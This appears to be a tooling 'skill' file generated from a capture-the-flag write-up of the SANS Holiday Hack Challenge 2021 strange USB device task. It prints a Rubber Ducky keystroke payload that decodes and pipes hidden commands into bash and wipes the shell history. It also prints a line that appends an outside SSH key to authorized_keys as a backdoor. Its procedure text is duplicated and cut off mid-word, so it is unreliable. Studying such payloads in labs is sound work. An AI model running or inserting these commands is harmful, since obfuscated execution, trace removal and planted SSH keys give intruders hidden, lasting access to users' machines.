---
id: challenge-objective-5-strange-usb-device-6d23c5
name: OBJECTIVE 5 - Strange USB Device
description: Assist the elves in reverse engineering the strange USB device. Visit Santa’s Talks Floor and hit up Jewel Loggins for advice.
category: reverse
triggers: [objective 5 - strange usb device, general, sans holiday hack challenge 2021, objective, strange, usb, device]
tools: [python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2021-31406fb92e07
source_type: challenge
version: 1.0.0
level: technique
depends_on: [reverse-category-overview]
references: [skill:reverse-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# OBJECTIVE 5 - Strange USB Device

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2021-31406fb92e07.json` (`TECH-25548C6F0DDDE043`)
**Source validation:** `imported`

## When to use

- OBJECTIVE 5 - Strange USB Device
- general
- SANS Holiday Hack Challenge 2021

## Steps

### 1. PROCEDURE :

The Strange USB Device is located on the 2nd floor in the Speaker Un-Preparedness Room (by the vending machine). At first glance there is a file inject.bin in the /mnt/USBDEVICE/ directory, the contents of which appear to be unreadable. From the hints and narrative, I know that this is some kind of Rubber Ducky USB device mounted to the terminal. Conveniently we also find mallard.py That hash at the start of the file is particularly interesting – it also seems to be followed by some handy instru

```python
DELAY 200
STRING echo ==gCzlXZr9FZlpXay9Ga0VXYvg2cz5yL+BiP+AyJt92YuIXZ39Gd0N3byZ2ajFmau4WdmxGbvJHdAB3bvd2Ytl3ajlGILFESV1mWVN2SChVYTp1VhNlRyQ1UkdFZopkbS1EbHpFSwdlVRJlRVNFdwM2SGVEZnRTaihmVXJ2ZRhVWvJFSJBTOtJ2ZV12YuVlMkd2dTVGb0dUSJ5UMVdGNXl1ZrhkYzZ0ValnQDRmd1cUS6x2RJpHbHFWVClHZOpVVTpnWwQFdSdEVIJlRS9GZyoVcKJTVzwWMkBDcWFGdW1GZvJFSTJHZIdlWKhkU14UbVBSYzJXLoN3cnAyboNWZ | rev | base64 -d | bash
ENTER
DELAY 600
STRING history -c && rm .bash_history && exit
ENTER
DELAY 600
GUI q
```

### 2. PROCEDURE : (command 2)

The Strange USB Device is located on the 2nd floor in the Speaker Un-Preparedness Room (by the vending machine). At first glance there is a file inject.bin in the /mnt/USBDEVICE/ directory, the contents of which appear to be unreadable. From the hints and narrative, I know that this is some kind of Rubber Ducky USB device mounted to the terminal. Conveniently we also find mallard.py That hash at the start of the file is particularly interesting – it also seems to be followed by some handy instru

```bash
echo 'ssh-rsa UmN5RHJZWHdrSHRodmVtaVp0d1l3U2JqZ2doRFRHTGRtT0ZzSUZNdyBUaGlzIGlzIG5vdCByZWFsbHkgYW4gU1NIIGtleSwgd2UncmUgbm90IHRoYXQgbWVhbi4gdEFKc0tSUFRQVWpHZGlMRnJhdWdST2FSaWZSaXBKcUZmUHAK ickymcgoop@trollfun.jackfrosttower.com' >> ~/.ssh/authorized_keys
```

## Placeholders to review

`DELAY`, `STRING`, `ENTER`, `GUI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
